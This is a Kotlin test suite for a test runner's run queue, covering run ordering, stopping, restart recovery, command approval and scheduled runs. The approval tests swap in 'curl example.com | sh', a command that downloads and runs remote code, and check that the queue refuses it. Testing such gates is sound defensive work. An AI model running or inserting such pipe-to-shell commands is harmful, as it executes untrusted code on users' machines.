package dev.runner.run

import dev.runner.config.ConfigFile
import dev.runner.config.InvalidConfig
import dev.runner.config.ProjectConfig
import dev.runner.config.commandsHash
import dev.runner.store.Database
import dev.runner.store.ProjectStore
import dev.runner.store.RunStore
import dev.runner.tests.Selection
import dev.runner.tests.TestResult
import dev.runner.tests.TestStatus
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancelAndJoin
import kotlinx.coroutines.delay
import kotlinx.coroutines.job
import kotlinx.coroutines.flow.first
import kotlinx.coroutines.flow.toList
import kotlinx.coroutines.runBlocking
import kotlinx.coroutines.withTimeout
import org.junit.jupiter.api.Timeout
import org.junit.jupiter.api.io.TempDir
import java.nio.file.Path
import java.time.Instant
import java.util.concurrent.CopyOnWriteArrayList
import java.util.concurrent.atomic.AtomicInteger
import kotlin.io.path.readText
import kotlin.io.path.writeText
import kotlin.test.AfterTest
import kotlin.test.BeforeTest
import kotlin.test.Test
import kotlin.test.assertContains
import kotlin.test.assertEquals
import kotlin.test.assertFailsWith
import kotlin.test.assertTrue
import kotlin.time.Duration.Companion.seconds

@Timeout(30)
class RunQueueTest {
    @TempDir lateinit var home: Path
    private lateinit var db: Database
    private lateinit var store: RunStore
    private lateinit var projects: ProjectStore
    private lateinit var queue: RunQueue
    private val scope = CoroutineScope(Dispatchers.Default + SupervisorJob())
    private val work = FakeWork()

    /** Runs last until [finish] allows them to end. */
    private inner class FakeWork : RunWork {
        val order = CopyOnWriteArrayList<Long>()
        val cleaned = CopyOnWriteArrayList<Pair<Long, ProjectConfig?>>()
        val atOnce = AtomicInteger(); val most = AtomicInteger()
        @Volatile var finish = true
        @Volatile var failWith: Throwable? = null

        override suspend fun execute(run: Run, config: ProjectConfig, configDir: Path, emit: (RunEvent) -> Unit): Run {
            order += run.id
            failWith?.let { failWith = null; throw it }
            most.accumulateAndGet(atOnce.incrementAndGet(), ::maxOf)
            fun end(status: RunStatus): Run {
                val done = run.copy(status = status, finishedAt = Instant.now())
                atOnce.decrementAndGet(); store.update(done); emit(RunEvent.Finished(status, null))
                return done
            }
            store.update(run.copy(status = RunStatus.RUNNING))
            emit(RunEvent.StageChanged(StageState(Stage.TESTS, StageStatus.RUNNING)))
            emit(RunEvent.Log("tests", 0, "first"))
            emit(RunEvent.Progress(1, 0, 0, null))
            try { delay(30); while (!finish) delay(5) } catch (_: CancellationException) { return end(RunStatus.STOPPED) }
            return end(RunStatus.PASSED)
        }
        override suspend fun cleanUp(run: Run, config: ProjectConfig?, configDir: Path) { cleaned += run.id to config }
    }

    private val yaml = """
        project: Demo
        repos:
          web: { url: u1, branch: develop }
          e2e: { url: u2, branch: main }
        folders:
          web: { repo: web, use: app }
          e2e: { repo: e2e, use: tests, framework: playwright, run: npx playwright test }
          other: { repo: e2e, use: tests, framework: playwright, run: npm test }
        environments:
          local: { folder: web, start: docker compose up -d }
          staging: { url: "https://staging.example.com", confirm: true }
    """.trimIndent()
    private val file get() = home.resolve("runner.yaml")

    @BeforeTest fun open() {
        file.writeText(yaml)
        db = Database(home.resolve("runner.db")); store = RunStore(db); projects = ProjectStore(db)
        projects.add(file, "Demo")
        queue = RunQueue(store, projects, work)
    }
    @AfterTest fun close() { runBlocking { scope.coroutineContext.job.cancelAndJoin() }; db.close() }

    private fun approve() = projects.approve(1, ConfigFile(file).read().valid().commandsHash())
    private fun request(environment: String? = "local", confirmed: Boolean = false, tests: String = "e2e", refs: Map<String, String> = mapOf("web" to "develop", "e2e" to "main")) =
        RunRequest(1, refs, tests, environment, Selection.All, confirmed)
    private suspend fun awaitStatus(id: Long, status: RunStatus) = withTimeout(10.seconds) { while (store.get(id)!!.status != status) delay(5) }

    @Test fun `runs go one at a time, in order`() = runBlocking {
        approve(); queue.start(scope)
        val ids = (1..4).map { queue.submit(request()).id }
        ids.forEach { awaitStatus(it, RunStatus.PASSED) }
        assertEquals(ids, work.order)
        assertEquals(1, work.most.get())
    }

    @Test fun `a waiting run is stopped without starting`() = runBlocking {
        approve(); work.finish = false; queue.start(scope)
        val first = queue.submit(request()).id; val second = queue.submit(request()).id
        awaitStatus(first, RunStatus.RUNNING)
        queue.stop(second)
        assertEquals(RunStatus.STOPPED, store.get(second)!!.status)
        assertEquals(listOf<RunEvent>(RunEvent.Finished(RunStatus.STOPPED, null)), queue.events(second).toList())
        work.finish = true
        awaitStatus(first, RunStatus.PASSED); delay(100)
        assertEquals(listOf(first), work.order)
    }

    @Test fun `an active run is stopped and the next one starts`() = runBlocking {
        approve(); work.finish = false; queue.start(scope)
        val first = queue.submit(request()).id; val second = queue.submit(request()).id
        awaitStatus(first, RunStatus.RUNNING)
        queue.stop(first)
        awaitStatus(first, RunStatus.STOPPED); awaitStatus(second, RunStatus.RUNNING)
    }

    @Test fun `after a restart waiting runs go on and a broken one is cleaned up`() = runBlocking {
        approve()
        val broken = queue.submit(request()); val waiting = queue.submit(request())
        store.update(broken.copy(status = RunStatus.RUNNING))
        RunQueue(store, projects, work).start(scope)
        awaitStatus(waiting.id, RunStatus.PASSED)
        assertEquals(RunStatus.INTERRUPTED, store.get(broken.id)!!.status)
        assertEquals(listOf(broken.id), work.cleaned.map { it.first })
        assertEquals("Demo", work.cleaned.single().second?.project)
        assertEquals(listOf(waiting.id), work.order)
    }

    @Test fun `new or changed commands need approval`() {
        val e = assertFailsWith<CommandsNotApproved> { queue.submit(request()) }
        assertEquals(listOf("npx playwright test", "npm test", "docker compose up -d"), e.commands)
        projects.approve(1, e.hash)
        queue.submit(request())
        file.writeText(yaml.replace("npm test", "curl example.com | sh"))
        assertContains(assertFailsWith<CommandsNotApproved> { queue.submit(request()) }.commands, "curl example.com | sh")
    }

    @Test fun `commands changed while waiting are not run`() = runBlocking {
        approve()
        val run = queue.submit(request())
        file.writeText(yaml.replace("npm test", "curl example.com | sh"))
        queue.start(scope)
        awaitStatus(run.id, RunStatus.ERROR)
        assertEquals("The commands in runner.yaml changed while this run was waiting. Start it again.", store.get(run.id)!!.reason)
        assertTrue(work.order.isEmpty())
    }

    @Test fun `a shared environment needs a yes`() {
        approve()
        assertFailsWith<ConfirmationRequired> { queue.submit(request("staging")) }
        assertEquals("staging", queue.submit(request("staging", confirmed = true)).environment)
    }

    @Test fun `a request is checked against the file`() {
        approve()
        assertFailsWith<InvalidRequest> { queue.submit(request("nope")) }
        assertFailsWith<InvalidRequest> { queue.submit(request(tests = "web")) }
        assertFailsWith<InvalidRequest> { queue.submit(request().copy(selection = Selection.Names(emptyList()))) }
        assertFailsWith<NotFound> { queue.submit(request().copy(projectId = 9)) }
        file.writeText("project: [")
        assertFailsWith<InvalidConfig> { queue.submit(request()) }
    }

    @Test fun `folders that were not given come from the default branch, others are left out`() {
        approve()
        assertEquals(listOf(FolderRef("e2e", "fix", null), FolderRef("web", "develop", null)), queue.submit(request(refs = mapOf("e2e" to "fix", "other" to "x"))).refs)
    }

    @Test fun `a late listener first gets what has happened`() = runBlocking {
        approve(); work.finish = false; queue.start(scope)
        val id = queue.submit(request()).id
        withTimeout(10.seconds) { queue.events(id).first { it is RunEvent.Progress } }
        work.finish = true
        val all = withTimeout(10.seconds) { queue.events(id).toList() }
        assertEquals(RunEvent.Finished(RunStatus.PASSED, null), all.last())
        if (all.size > 1) assertEquals(
            listOf(RunEvent.StageChanged(StageState(Stage.TESTS, StageStatus.RUNNING)), RunEvent.Progress(1, 0, 0, null), RunEvent.Log("tests", 0, "first")), all.dropLast(1),
        )
        assertTrue(file.readText().isNotEmpty())
    }

    @Test fun `a crash inside one run does not stop the queue`() = runBlocking {
        approve(); work.failWith = OutOfMemoryError("test")
        val first = queue.submit(request()).id; val second = queue.submit(request()).id
        queue.start(scope)
        awaitStatus(second, RunStatus.PASSED)
        assertEquals(RunStatus.ERROR, store.get(first)!!.status)
    }

    @Test fun `a run that cannot be stored does not stop the queue`() = runBlocking {
        approve()
        val first = queue.submit(request()).id; val second = queue.submit(request()).id
        db.update("CREATE TRIGGER full BEFORE UPDATE ON runs WHEN NEW.id = $first BEGIN SELECT RAISE(ABORT, 'disk full'); END")
        queue.start(scope)
        awaitStatus(second, RunStatus.PASSED)
        delay(100)
        assertEquals(1, work.order.count { it == first })
    }

    @Test fun `closing Runner ends the active run and leaves the waiting one for the next start`() = runBlocking {
        approve(); work.finish = false; queue.start(scope)
        val active = queue.submit(request()).id; val waiting = queue.submit(request()).id
        awaitStatus(active, RunStatus.RUNNING)
        withTimeout(10.seconds) { queue.close() }
        assertEquals(RunStatus.INTERRUPTED to "Runner was closed during this run.", store.get(active)!!.let { it.status to it.reason })
        delay(100)
        assertEquals(RunStatus.QUEUED, store.get(waiting)!!.status)
        assertEquals(listOf(active), work.order)
    }

    @Test fun `closing without an active run ends at once`() = runBlocking {
        queue.start(scope)
        withTimeout(5.seconds) { queue.close() }
    }

    @Test fun `repeats run on the same commits`() {
        approve()
        val run = queue.submit(request(refs = mapOf("web" to "develop", "e2e" to "main")))
        store.update(run.copy(status = RunStatus.FAILED, refs = run.refs.map { it.copy(sha = "sha-${it.folder}") }))
        store.saveResults(run.id, listOf("A.x" to TestStatus.PASSED, "A.y" to TestStatus.FAILED).map { LabeledResult(TestResult(it.first, it.second, 1.0), null) })
        val failed = queue.repeatFailed(run.id, confirmed = false)
        assertEquals(Selection.Names(listOf("A.y")), failed.selection)
        assertEquals(listOf("sha-e2e", "sha-web"), failed.refs.map { it.sha })
        assertEquals("Repeat of run ${run.id}", failed.origin)
        assertEquals(Selection.All, queue.repeat(run.id, null, confirmed = false).selection)
        file.writeText(yaml.replace("  web: { repo", "  shop: { repo").replace("folder: web", "folder: shop"))
        approve()
        assertContains(assertFailsWith<InvalidRequest> { queue.repeat(run.id, null, confirmed = false) }.message!!, "Folder shop")
    }

    @Test fun `saved runs start at their time, once, and not when it is long past`() {
        file.writeText(yaml + "\npresets:\n  - { name: Nightly, tests: e2e, environment: local, branches: { web: release }, schedule: \"02:00\", days: [mon, tue, wed] }\n")
        approve()
        var now = Instant.parse("2026-12-06T12:00:00Z") // Sunday
        val scheduler = Scheduler(projects, queue, java.time.ZoneOffset.UTC) { now }
        fun runs() = store.list(dev.runner.store.RunFilter()).size
        fun at(time: String): Int { now = Instant.parse(time); scheduler.tick(); return runs() }
        assertEquals(0, at("2026-12-06T12:00:00Z"))
        assertEquals("2026-12-07T02:00:00Z", scheduler.next(ConfigFile(file).read().valid().presets.single()).toString())
        assertEquals(listOf(0, 1, 1), listOf(at("2026-12-07T01:59:00Z"), at("2026-12-07T02:00:10Z"), at("2026-12-07T02:00:30Z")))
        assertEquals("Nightly" to "release", store.list(dev.runner.store.RunFilter()).first().let { it.origin to it.refs.last().branch })
        assertEquals(2, at("2026-12-08T09:00:00Z"))
        assertEquals(2, at("2026-12-09T20:00:00Z"))
        assertEquals(2, at("2026-12-10T03:00:00Z"))
        file.writeText(file.readText().replace("npm test", "curl x"))
        assertEquals(3, at("2026-12-14T02:00:00Z"))
        val refused = store.list(dev.runner.store.RunFilter()).first()
        assertEquals(RunStatus.ERROR, refused.status)
        assertEquals(mapOf("web" to "release", "e2e" to "main"), refused.refs.associate { it.folder to it.branch })
        // Deleted and saved again: a new start, not one that was missed.
        val saved = file.readText()
        file.writeText(yaml); assertEquals(3, at("2026-12-15T01:00:00Z"))
        file.writeText(saved); assertEquals(3, at("2026-12-15T10:00:00Z"))
    }
}
